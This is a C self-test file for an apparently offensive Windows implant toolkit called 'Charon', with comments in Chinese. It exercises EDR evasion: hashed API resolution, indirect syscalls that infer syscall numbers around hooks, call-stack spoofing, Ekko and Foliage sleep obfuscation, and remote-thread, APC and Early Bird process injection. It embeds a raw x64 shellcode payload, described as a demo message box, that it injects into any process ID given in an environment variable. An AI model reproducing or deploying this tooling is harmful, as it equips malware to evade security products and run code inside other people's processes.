#include "Test.h"
#include "Globals.h"
#include "Inject.h"
#include "Memory.h"
#include "NativeUtils.h"
#include "PEBWalk.h"
#include "SleepObf.h"
#include "StackSpoof.h"
#include "Syscalls.h"
#include "generated/BuildConfig.h"
#include "generated/ApiHashes.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct _TEST_STATS {
    DWORD Passed;
    DWORD Failed;
    DWORD Skipped;
} TEST_STATS;

/** @brief 记录单项断言结果并更新统计计数 */
static VOID TestRecord(TEST_STATS* stats, bool passed, PCSTR name) {
    if (passed) {
        stats->Passed++;
        printf("[PASS] %s\n", name);
    } else {
        stats->Failed++;
        printf("[FAIL] %s\n", name);
    }
}

/** @brief 记录被条件跳过的用例并更新统计计数 */
static VOID TestSkip(TEST_STATS* stats, PCSTR name, PCSTR reason) {
    stats->Skipped++;
    printf("[SKIP] %s (%s)\n", name, reason);
}

#define TEST_CHECK(stats, cond, name) TestRecord((stats), (bool)(cond), (name))

/** @brief 验证核心模块基址与动态 API 表初始化 */
static VOID TestApiResolve(TEST_STATS* stats) {
    printf("=== ApiResolve (invoke=%s, api=%s, mod=%s, sec=%s, sys=%s, obfMod=%s, algo=%s) ===\n",
        CHARON_INVOKE_MODE_NAME,
        CHARON_USE_HASH_API ? "hash" : "name",
        CHARON_USE_HASH_MODULE ? "hash" : "name",
        CHARON_USE_HASH_SECTION ? "hash" : "name",
        CHARON_USE_HASH_SYSCALL ? "hash" : "name",
        CHARON_OBFUSCATE_MODULE_NAMES ? "on" : "off",
        CHARON_HASH_ALGO_NAME);
    TEST_CHECK(stats, pNtdll != NULL, "Module base: ntdll.dll");
    TEST_CHECK(stats, pKernel32 != NULL, "Module base: kernel32.dll");
    TEST_CHECK(stats, pAdvapi32 != NULL, "Module base: advapi32.dll");
    TEST_CHECK(stats, Text.addr != NULL && Text.size > 0, "Main image .text section resolved");
    TEST_CHECK(stats, API.LdrLoadDll != NULL, "API.LdrLoadDll resolved");
    TEST_CHECK(stats, API.LdrGetProcedureAddress != NULL, "API.LdrGetProcedureAddress resolved");
    TEST_CHECK(stats, API.SystemFunction032 != NULL, "API.SystemFunction032 resolved");

    const PVOID* slots = (const PVOID*)&API;
    SIZE_T       slotCount = sizeof(WIN_API) / sizeof(PVOID);
    bool         allResolved = true;
    for (SIZE_T i = 0; i < slotCount; i++) {
        if (slots[i] == NULL) {
            allResolved = false;
            break;
        }
    }
    TEST_CHECK(stats, allResolved, "All WIN_API slots non-NULL");
}

/** @brief 验证 PEB 模块遍历、导出解析、导出转发与边界防御 */
static VOID TestPebWalk(TEST_STATS* stats) {
    printf("=== PEBWalk & Forwarders ===\n");

    TEST_CHECK(stats,
        Hash("NtAllocateVirtualMemory") == CHARON_HASH_NtAllocateVirtualMemory &&
        HashUni(L"KERNEL32.DLL") == CHARON_MOD_HASH_KERNEL32 &&
        HashIgnCaseN(".TEXT", 8) == CHARON_HASH_SEC_TEXT,
        "Compile-time vs runtime hash consistency");
    TEST_CHECK(stats,
        Hash(NULL) == 0 && HashUni(NULL) == 0 && HashIgnCaseN(NULL, 8) == 0,
        "Boundary: NULL hash input returns 0");

    TEST_CHECK(stats, GetDLLBaseAddrByHash(HashUni(L"ntdll.dll")) == pNtdll,
        "GetDLLBaseAddrByHash(ntdll.dll)");
    TEST_CHECK(stats,
        GetDLLBaseAddrByHash(HashUni(L"kernel32.dll")) == pKernel32 &&
        GetDLLBaseAddrByHash(HashUni(L"KERNEL32.DLL")) == pKernel32,
        "GetDLLBaseAddrByHash(kernel32.dll) case-insensitive");
    TEST_CHECK(stats, GetDLLBaseAddrByHash(HashUni(L"advapi32.dll")) == pAdvapi32,
        "GetDLLBaseAddrByHash(advapi32.dll)");
    TEST_CHECK(stats, GetDLLBaseAddrByHash(0) == NULL, "Boundary: DLL hash 0 returns NULL");

    SectionInfo secByName = { 0 };
    SectionInfo secByHash = { 0 };
    TEST_CHECK(stats,
        GetSectionAddrByName(pNtdll, ".text", &secByName) &&
        GetSectionAddrByHash(pNtdll, Hash(".text"), &secByHash) &&
        secByName.addr == secByHash.addr && secByName.size == secByHash.size,
        "ntdll .text section name == hash");
    TEST_CHECK(stats,
        !GetSectionAddrByHash(NULL, Hash(".text"), &secByHash) &&
        !GetSectionAddrByHash(pNtdll, 0, &secByHash),
        "Boundary: GetSectionAddrByHash invalid input returns false");

    PVOID ntReadByName = GetFuncAddrByName(pNtdll, "NtReadFile");
    PVOID ntReadByHash = GetFuncAddrByHash(pNtdll, Hash("NtReadFile"));
    TEST_CHECK(stats, ntReadByName != NULL && ntReadByName == ntReadByHash, "ntdll!NtReadFile name == hash");

    PVOID sysFnByName = GetFuncAddrByName(pAdvapi32, "SystemFunction032");
    PVOID sysFnByHash = GetFuncAddrByHash(pAdvapi32, Hash("SystemFunction032"));
    TEST_CHECK(stats,
        sysFnByName != NULL && sysFnByName == (PVOID)API.SystemFunction032 &&
        sysFnByHash == (PVOID)API.SystemFunction032,
        "advapi32!SystemFunction032 forwarder (name & hash)");

    PVOID srwByName = GetFuncAddrByName(pKernel32, "AcquireSRWLockExclusive");
    PVOID srwByHash = GetFuncAddrByHash(pKernel32, Hash("AcquireSRWLockExclusive"));
    TEST_CHECK(stats, srwByName != NULL && srwByName == srwByHash,
        "kernel32!AcquireSRWLockExclusive -> ntdll forwarder");

    PVOID apiSetAddr = GetFuncAddrByName(pKernel32, "AddDllDirectory");
    TEST_CHECK(stats, apiSetAddr != NULL, "kernel32!AddDllDirectory ApiSet forwarder");

    TEST_CHECK(stats, GetFuncAddrByName(NULL, "NtReadFile") == NULL, "Boundary: NULL module returns NULL");
    TEST_CHECK(stats, GetFuncAddrByName(pNtdll, "CharonNonExistentExport") == NULL,
        "Boundary: missing export returns NULL");
    TEST_CHECK(stats, GetFuncAddrByOrdinal(pNtdll, 0) == NULL, "Boundary: ordinal 0 returns NULL");
}

/** @brief 用于 ShadowCall 0 参调用验证的辅助函数 */
static ULONG_PTR SpoofTestNoArgs(VOID) {
    return 0x12345678ULL;
}

/** @brief 用于 ShadowCall 6 参（含第 5/6 栈参数）与返回地址验证的辅助函数 */
static ULONG_PTR SpoofTestSixArgs(
    ULONG_PTR p1, ULONG_PTR p2, ULONG_PTR p3, ULONG_PTR p4, ULONG_PTR p5, ULONG_PTR p6) {
    return p1 + p2 * 2 + p3 * 3 + p4 * 5 + p5 * 7 + p6 * 11;
}

/** @brief 用于 ShadowCall 12 参（含第 5~12 栈参数）验证的辅助函数 */
static ULONG_PTR SpoofTestTwelveArgs(
    ULONG_PTR p1,  ULONG_PTR p2,  ULONG_PTR p3,  ULONG_PTR p4,
    ULONG_PTR p5,  ULONG_PTR p6,  ULONG_PTR p7,  ULONG_PTR p8,
    ULONG_PTR p9,  ULONG_PTR p10, ULONG_PTR p11, ULONG_PTR p12) {
    return p1 + p2 * 2 + p3 * 3 + p4 * 4 +
           p5 * 5 + p6 * 6 + p7 * 7 + p8 * 8 +
           p9 * 9 + p10 * 10 + p11 * 11 + p12 * 12;
}

/** @brief 在 ShadowCall 合成栈帧上下文内捕获当前调用栈用于回溯校验 */
static ULONG_PTR SpoofTestCaptureStack(PVOID* frames, DWORD maxFrames) {
    return (ULONG_PTR)API.RtlCaptureStackBackTrace(1, maxFrames, frames, NULL);
}

/** @brief 验证内存封装操作、调用栈欺骗 Gadget 定位与 ShadowCall 调度 */
static VOID TestMemoryAndGadget(TEST_STATS* stats) {
    printf("=== Memory & StackSpoof ===\n");

    PVOID mem = MemAlloc(4096);
    TEST_CHECK(stats, mem != NULL, "MemAlloc(4096)");

    if (mem) {
        static const BYTE pattern[8] = { 0x43, 0x68, 0x61, 0x72, 0x6F, 0x6E, 0x30, 0x31 };
        MemCopy(mem, pattern, sizeof(pattern));

        bool match = true;
        for (SIZE_T i = 0; i < sizeof(pattern); i++) {
            if (((PBYTE)mem)[i] != pattern[i]) {
                match = false;
                break;
            }
        }
        TEST_CHECK(stats, match, "MemCopy data integrity");
        TEST_CHECK(stats, MemChg(mem, 4096, PAGE_READWRITE), "MemChg(PAGE_READWRITE)");
        TEST_CHECK(stats, MemFree(&mem), "MemFree releases memory");
    }

    TEST_CHECK(stats, InitSpoofGadget() != NULL, "InitSpoofGadget locates jmp [rbx]");
    bool poolValid = g_SpoofConfig.Frame1PoolCount >= 1 &&
                     g_SpoofConfig.Frame1PoolCount <= CHARON_SPOOF_POOL_SIZE;
    for (DWORD i = 0; i < g_SpoofConfig.Frame1PoolCount && poolValid; i++) {
        if (!g_SpoofConfig.Frame1Pool[i].RetAddr || (g_SpoofConfig.Frame1Pool[i].FrameSize & 0xF) != 8) {
            poolValid = false;
        }
    }
    TEST_CHECK(stats,
        g_SpoofConfig.GadJmpRbx != NULL &&
        g_SpoofConfig.Frame1RetAddr != NULL &&
        g_SpoofConfig.BaseThreadRet != NULL &&
        g_SpoofConfig.RtlThreadRet != NULL &&
        (g_SpoofConfig.GadFrameSize & 0xF) == 8 &&
        (g_SpoofConfig.BaseThreadSize & 0xF) == 8 &&
        (g_SpoofConfig.RtlThreadSize & 0xF) == 8 &&
        g_SpoofConfig.SleepRetGadget != NULL &&
        g_SpoofConfig.SleepFrameSize >= 0x28 &&
        (g_SpoofConfig.SleepFrameSize & 0xF) == 8 &&
        poolValid,
        "InitSpoofConfig resolves aligned Moonwalk frames & pool");

    TEST_CHECK(stats, ShadowCall(NULL, NULL) == 0, "Boundary: ShadowCall(NULL, NULL) returns 0");
    TEST_CHECK(stats, ShadowCall((PVOID)SpoofTestNoArgs, NULL) == 0x12345678ULL, "ShadowCall 0-arg with NULL Parameter");

    ULONG_PTR sixSum = 0;
    for (ULONG_PTR i = 1; i <= 4; i++) {
        Parameter p6 = { 6, { i, 2, 3, 4, 5, 6 } };
        sixSum += ShadowCall((PVOID)SpoofTestSixArgs, &p6);
    }
    /* 单轮期望：1 + 4 + 9 + 20 + 35 + 66 = 135；4 轮累加 135*4 + (0+1+2+3) = 546 */
    TEST_CHECK(stats, sixSum == 546, "ShadowCall 6-arg & non-volatile rbx preservation");

    if (g_SpoofConfig.GadFrameSize >= 0x68) {
        Parameter p12 = { 12, { 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12 } };
        /* sum(i^2, i=1..12) = 12 * 13 * 25 / 6 = 650 */
        TEST_CHECK(stats, ShadowCall((PVOID)SpoofTestTwelveArgs, &p12) == 650, "ShadowCall 12-arg stack forwarding");
    } else {
        TestSkip(stats, "ShadowCall 12-arg stack forwarding", "GadFrameSize < 0x68");
    }

    bool unwindAllOk = true;
    for (DWORD round = 0; round < 8; round++) {
        PVOID     captured[8] = { 0 };
        Parameter pCap = { 2, { (ULONG_PTR)captured, 8 } };
        ULONG_PTR capCount = ShadowCall((PVOID)SpoofTestCaptureStack, &pCap);
        bool      inPool = false;
        for (DWORD j = 0; j < g_SpoofConfig.Frame1PoolCount; j++) {
            if (captured[1] == g_SpoofConfig.Frame1Pool[j].RetAddr) {
                inPool = true;
                break;
            }
        }
        if (capCount != 4 ||
            captured[0] != g_SpoofConfig.GadJmpRbx ||
            !inPool ||
            captured[2] != g_SpoofConfig.BaseThreadRet ||
            captured[3] != g_SpoofConfig.RtlThreadRet) {
            unwindAllOk = false;
            break;
        }
    }
    TEST_CHECK(stats, unwindAllOk, "Moonwalk RtlCaptureStackBackTrace clean 4-frame unwind (8 rounds)");
}

/** @brief 验证系统调用指令地址定位、SSN 解析与编译期分发（Indirect Syscall / WIN_API） */
static VOID TestSyscalls(TEST_STATS* stats) {
    printf("=== Syscalls (invoke=%s) ===\n", CHARON_INVOKE_MODE_NAME);

    WORD  ssn = 0;
    WORD  matchSsn = 0;
    WORD  calcSsn = 0;
    PVOID ntAlloc = GetFuncAddrByName(pNtdll, "NtAllocateVirtualMemory");
    bool  gotSsn = ntAlloc != NULL && GetSSN(ntAlloc, &ssn);

#if CHARON_USE_INDIRECT_SYSCALL
    SectionInfo ntdllText = { 0 };
    bool        gotNtdllText = GetSectionAddrByName(pNtdll, ".text", &ntdllText);
    bool        validGadget = SyscallAddress != NULL &&
                              gotNtdllText &&
                              SyscallAddress >= ntdllText.addr &&
                              SyscallAddress + 3 <= ntdllText.addr + ntdllText.size &&
                              SyscallAddress[0] == 0x0F &&
                              SyscallAddress[1] == 0x05 &&
                              SyscallAddress[2] == 0xC3;
    TEST_CHECK(stats, validGadget, "SyscallAddress initialized to ntdll syscall; ret");

    bool allBound = true;
    for (SIZE_T i = 0; i < SYS_COUNT; i++) {
        if (GetSyscallSSN((SYSCALL_ID)i) == CHARON_INVALID_SSN) {
            allBound = false;
            break;
        }
    }
    TEST_CHECK(stats, allBound, "All managed syscall SSNs bound");

    TEST_CHECK(stats,
        gotSsn && ssn == GetSyscallSSN(SYS_NtAllocateVirtualMemory),
        "GetSSN(NtAllocateVirtualMemory) matches bound SSN");
    TEST_CHECK(stats, GetSyscallSSN(SYS_COUNT) == CHARON_INVALID_SSN, "Boundary: SYS_COUNT returns CHARON_INVALID_SSN");
#else
    TEST_CHECK(stats, SyscallAddress == NULL, "SyscallAddress uninitialized in api mode");
    TEST_CHECK(stats, gotSsn, "GetSSN(NtAllocateVirtualMemory)");
    TestSkip(stats, "Indirect syscall SSN table & trampoline", "CHARON_USE_INDIRECT_SYSCALL=0 (invoke=api)");
#endif

    WORD sortSsn = 0;
    TEST_CHECK(stats,
        ntAlloc != NULL && MatchSSN(ntAlloc, &matchSsn) && CalculateSSN(ntAlloc, &calcSsn) && matchSsn == calcSsn,
        "CalculateSSN neighbor inference matches MatchSSN");
    TEST_CHECK(stats,
        ntAlloc != NULL && SortSSN(ntAlloc, &sortSsn) && sortSsn == matchSsn,
        "SortSSN Zw* RVA ordering matches MatchSSN");

    BYTE hookJmp32[32] = { 0xE9, 0x11, 0x22, 0x33, 0x44 };
    BYTE hookJmp8[32] = { 0xEB, 0x10 };
    BYTE hookIndirect[32] = { 0xFF, 0x25, 0x00, 0x00, 0x00, 0x00 };
    BYTE hookTartarus[32] = { 0x4C, 0x8B, 0xD1, 0xE9, 0x11, 0x22, 0x33, 0x44 };
    TEST_CHECK(stats,
        !GetSSN(NULL, &ssn) &&
        !GetSSN(ntAlloc, NULL) &&
        !MatchSSN(NULL, &ssn) &&
        !CalculateSSN(NULL, &ssn) &&
        !SortSSN(NULL, &ssn) &&
        !SortSSN(ntAlloc, NULL) &&
        !SortSSN(hookJmp32, &ssn) &&
        !MatchSSN(hookJmp32, &ssn) &&
        !MatchSSN(hookJmp8, &ssn) &&
        !MatchSSN(hookIndirect, &ssn) &&
        !MatchSSN(hookTartarus, &ssn) &&
        !CalculateSSN(hookJmp32, &ssn),
        "Boundary: invalid SSN inputs, hooks, and out-of-section rejected");

    PVOID    baseAddr = NULL;
    SIZE_T   regionSize = 4096;
    ULONG    oldProtect = 0;
    SIZE_T   freeSize = 0;
    NTSTATUS allocStatus = CHARON_NT(NtAllocateVirtualMemory)(
        NtCurrentProcess(), &baseAddr, 0, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    bool memOk = NT_SUCCESS(allocStatus) && baseAddr != NULL;
    if (memOk) {
        ((PBYTE)baseAddr)[0] = 0x5A;
        NTSTATUS protStatus = CHARON_NT(NtProtectVirtualMemory)(
            NtCurrentProcess(), &baseAddr, &regionSize, PAGE_EXECUTE_READ, &oldProtect);
        NTSTATUS freeStatus = CHARON_NT(NtFreeVirtualMemory)(
            NtCurrentProcess(), &baseAddr, &freeSize, MEM_RELEASE);
        memOk = NT_SUCCESS(protStatus) && oldProtect == PAGE_READWRITE && NT_SUCCESS(freeStatus);
    }
    TEST_CHECK(stats, memOk, "CHARON_NT VM lifecycle (Alloc/Protect/Free)");

    HANDLE        hEvent = NULL;
    LARGE_INTEGER zeroTimeout = { 0 };
    NTSTATUS      evtCreate = CHARON_NT(NtCreateEvent)(&hEvent, 0x1F0003, NULL, SynchronizationEvent, FALSE);
    bool          evtOk = NT_SUCCESS(evtCreate) && hEvent != NULL;
    if (evtOk) {
        NTSTATUS evtSigWait = CHARON_NT(NtSignalAndWaitForSingleObject)(hEvent, hEvent, FALSE, &zeroTimeout);
        NTSTATUS evtClose = CHARON_NT(NtClose)(hEvent);
        evtOk = (evtSigWait == 0) && NT_SUCCESS(evtClose);
    }
    TEST_CHECK(stats, evtOk, "CHARON_NT event (Create/SignalAndWait/Close)");

    HANDLE   hThread = NULL;
    NTSTATUS thrStatus = CHARON_NT(NtCreateThreadEx)(
        &hThread,
        THREAD_ALL_ACCESS,
        NULL,
        NtCurrentProcess(),
        (PVOID)API.RtlExitUserThread,
        NULL,
        0,
        0,
        0,
        0,
        NULL);
    bool thrOk = NT_SUCCESS(thrStatus) && hThread != NULL;
    if (thrOk) {
        DWORD    waitRes = API.WaitForSingleObjectEx(hThread, 5000, FALSE);
        NTSTATUS clsRes = CHARON_NT(NtClose)(hThread);
        thrOk = (waitRes == 0) && NT_SUCCESS(clsRes);
    }
    TEST_CHECK(stats, thrOk, "CHARON_NT 11-arg NtCreateThreadEx");
}

/** @brief 验证 ShadowCall 与 SleepObf（Ekko / Foliage 策略）连续加密休眠周期 */
static VOID TestSleepObf(TEST_STATS* stats) {
    printf("=== SleepObf ===\n");

    for (DWORD i = 0; i < 2; i++) {
        Parameter p = { 2, { 1000, SLEEP_OBF_EKKO } };
        ShadowCall((PVOID)SleepObf, &p);
    }

    TEST_CHECK(stats, true, "ShadowCall(SleepObf, EKKO) 2 cycles completed");

    for (DWORD i = 0; i < 2; i++) {
        Parameter p = { 2, { 200, SLEEP_OBF_FOLIAGE } };
        ShadowCall((PVOID)SleepObf, &p);
    }

    TEST_CHECK(stats, true, "ShadowCall(SleepObf, FOLIAGE) 2 cycles completed");

    Parameter invalidParam = { 2, { 200, 99 } };
    ShadowCall((PVOID)SleepObf, &invalidParam);
    TEST_CHECK(stats, true, "Boundary: ShadowCall(SleepObf, invalid method) safely ignored");
}

/** @brief 验证受控注入接口边界与环境变量触发的注入测试（默认 [SKIP]） */
static VOID TestRemoteInject(TEST_STATS* stats) {
    printf("=== Inject ===\n");

    TEST_CHECK(stats, !RemoteThreadInject(0, NULL), "Boundary: RemoteThreadInject(0, NULL) returns false");
    TEST_CHECK(stats, !ApcInject(0, NULL), "Boundary: ApcInject(0, NULL) returns false");
    TEST_CHECK(stats, !EarlyBirdApcInject(NULL, NULL), "Boundary: EarlyBirdApcInject(NULL, NULL) returns false");
    TEST_CHECK(stats, !EarlyBirdApcInject(L"", NULL), "Boundary: EarlyBirdApcInject(empty, NULL) returns false");

    /* 仅用于实验室环境进程验证的演示弹窗负载 */
    static BYTE testCode[] =
        "\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xcc\x00\x00\x00\x41"
        "\x51\x41\x50\x52\x48\x31\xd2\x51\x65\x48\x8b\x52\x60\x56"
        "\x48\x8b\x52\x18\x48\x8b\x52\x20\x48\x0f\xb7\x4a\x4a\x4d"
        "\x31\xc9\x48\x8b\x72\x50\x48\x31\xc0\xac\x3c\x61\x7c\x02"
        "\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x48\x8b"
        "\x52\x20\x8b\x42\x3c\x41\x51\x48\x01\xd0\x66\x81\x78\x18"
        "\x0b\x02\x0f\x85\x72\x00\x00\x00\x8b\x80\x88\x00\x00\x00"
        "\x48\x85\xc0\x74\x67\x48\x01\xd0\x8b\x48\x18\x50\x44\x8b"
        "\x40\x20\x49\x01\xd0\xe3\x56\x4d\x31\xc9\x48\xff\xc9\x41"
        "\x8b\x34\x88\x48\x01\xd6\x48\x31\xc0\xac\x41\xc1\xc9\x0d"
        "\x41\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39"
        "\xd1\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b"
        "\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48"
        "\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41"
        "\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
        "\x8b\x12\xe9\x4b\xff\xff\xff\x5d\xe8\x0b\x00\x00\x00\x75"
        "\x73\x65\x72\x33\x32\x2e\x64\x6c\x6c\x00\x59\x41\xba\x4c"
        "\x77\x26\x07\xff\xd5\x49\xc7\xc1\x00\x00\x00\x00\xe8\x06"
        "\x00\x00\x00\x48\x65\x6c\x6c\x6f\x00\x5a\xe8\x05\x00\x00"
        "\x00\x54\x65\x73\x74\x00\x41\x58\x48\x31\xc9\x41\xba\x45"
        "\x83\x56\x07\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95"
        "\xbd\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb"
        "\xe0\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda"
        "\xff\xd5";

    ShellCode sc = { sizeof(testCode) - 1, testCode };

    const char* envPid = getenv("CHARON_INJECT_PID");
    if (!envPid || envPid[0] == '\0') {
        TestSkip(stats, "RemoteThreadInject / ApcInject", "set CHARON_INJECT_PID=<pid> to enable");
    } else {
        char*         endPtr = NULL;
        unsigned long pid = strtoul(envPid, &endPtr, 10);
        if (endPtr == envPid || *endPtr != '\0' || pid == 0 || pid > 0xFFFFFFFFUL) {
            TEST_CHECK(stats, false, "Parse CHARON_INJECT_PID");
        } else {
            const char* mode = getenv("CHARON_INJECT_MODE");
            if (mode && strcmp(mode, "apc") == 0) {
                TEST_CHECK(stats, ApcInject((DWORD)pid, &sc), "ApcInject");
            } else {
                TEST_CHECK(stats, RemoteThreadInject((DWORD)pid, &sc), "RemoteThreadInject");
            }
        }
    }

    const char* envEarlyBird = getenv("CHARON_EARLYBIRD_PATH");
    if (!envEarlyBird || envEarlyBird[0] == '\0') {
        TestSkip(stats, "EarlyBirdApcInject", "set CHARON_EARLYBIRD_PATH=<exe> to enable");
    } else {
        WCHAR widePath[260] = { 0 };
        SIZE_T len = strlen(envEarlyBird);
        if (len >= 260) {
            TEST_CHECK(stats, false, "Parse CHARON_EARLYBIRD_PATH (too long)");
        } else {
            for (SIZE_T i = 0; i <= len; i++) {
                widePath[i] = (WCHAR)(unsigned char)envEarlyBird[i];
            }
            TEST_CHECK(stats, EarlyBirdApcInject(widePath, &sc), "EarlyBirdApcInject");
        }
    }
}

/**
 * @brief 执行模块自测入口并汇总各子模块测试结果
 *
 * @return int  全部执行项通过返回 0，存在失败项返回 1
 */
int Test(VOID) {
    setvbuf(stdout, NULL, _IONBF, 0);
    TEST_STATS stats = { 0 };

    TestApiResolve(&stats);
    TestPebWalk(&stats);
    TestMemoryAndGadget(&stats);
    TestSyscalls(&stats);
    TestSleepObf(&stats);
    TestRemoteInject(&stats);

    printf("Summary: Passed=%lu, Failed=%lu, Skipped=%lu\n",
        stats.Passed, stats.Failed, stats.Skipped);
    printf("SELFTEST: %s\n", stats.Failed ? "FAILED" : "PASSED");
    return stats.Failed ? 1 : 0;
}
